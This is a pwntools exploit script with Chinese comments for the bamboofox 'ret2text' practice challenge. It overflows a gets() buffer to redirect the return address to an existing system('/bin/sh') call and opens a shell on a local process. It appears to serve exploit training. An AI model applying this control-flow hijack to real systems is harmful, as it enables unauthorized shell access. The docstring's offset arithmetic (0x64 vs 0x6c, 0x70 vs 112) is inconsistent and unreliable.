#!/usr/bin/env python3
"""
ret2text — 基础控制流劫持
=========================
程序：bamboofox 提供的 ret2text（32 位 i386 ELF）

漏洞：main() 中使用 gets()，不限制输入长度，导致栈溢出。
利用：overflow 覆盖返回地址 → 跳转到 secure() 中已有的 system("/bin/sh") 调用（0x0804863a）

保护状态（checksec 结果）：
  Arch:    i386-32-little
  RELRO:   Partial RELRO
  Stack:   No canary found
  NX:      NX enabled
  PIE:     No PIE

说明：
  NX 只防止"执行写入内存的新代码"，不防止"跳转到程序中已有的代码"。
  ret2text 正是利用了这一点：我们不写入任何新指令，只修改返回地址。

栈帧分析：
  - buf 位于 [ebp-0x64]，即距 ebp 0x64 字节
  - 返回地址在 [ebp+4]
  - 偏移量 = 0x64 + 4 = 0x6c + 4 = 0x70 字节（0x6c to EBP, +4 for saved EBP）
"""

from pwn import *

# 目标文件
BINARY = './binaries/ret2text'

def exploit(debug=False):
    elf = ELF(BINARY)

    if debug:
        p = gdb.debug(BINARY, '''
            b *0x080486ae
            continue
        ''')
    else:
        p = process(BINARY)

    # secure() 中 system("/bin/sh") 的地址
    # 通过 IDA/objdump 找到：0x0804863a
    target_addr = 0x0804863a

    # 偏移计算：
    #   - buf 在栈上相对 esp+0x1c，调试确认距离 EBP 为 0x6c
    #   - EBP 保存的是 caller's EBP（4 字节）
    #   - 返回地址在 EBP+4 之后
    offset = 0x6c + 4  # 112 字节填充到返回地址

    payload = b'A' * offset + p32(target_addr)

    log.info(f"target: {hex(target_addr)}")
    log.info(f"payload length: {len(payload)}")

    p.recvuntil(b'know anything?')
    p.sendline(payload)
    p.interactive()

if __name__ == '__main__':
    exploit()
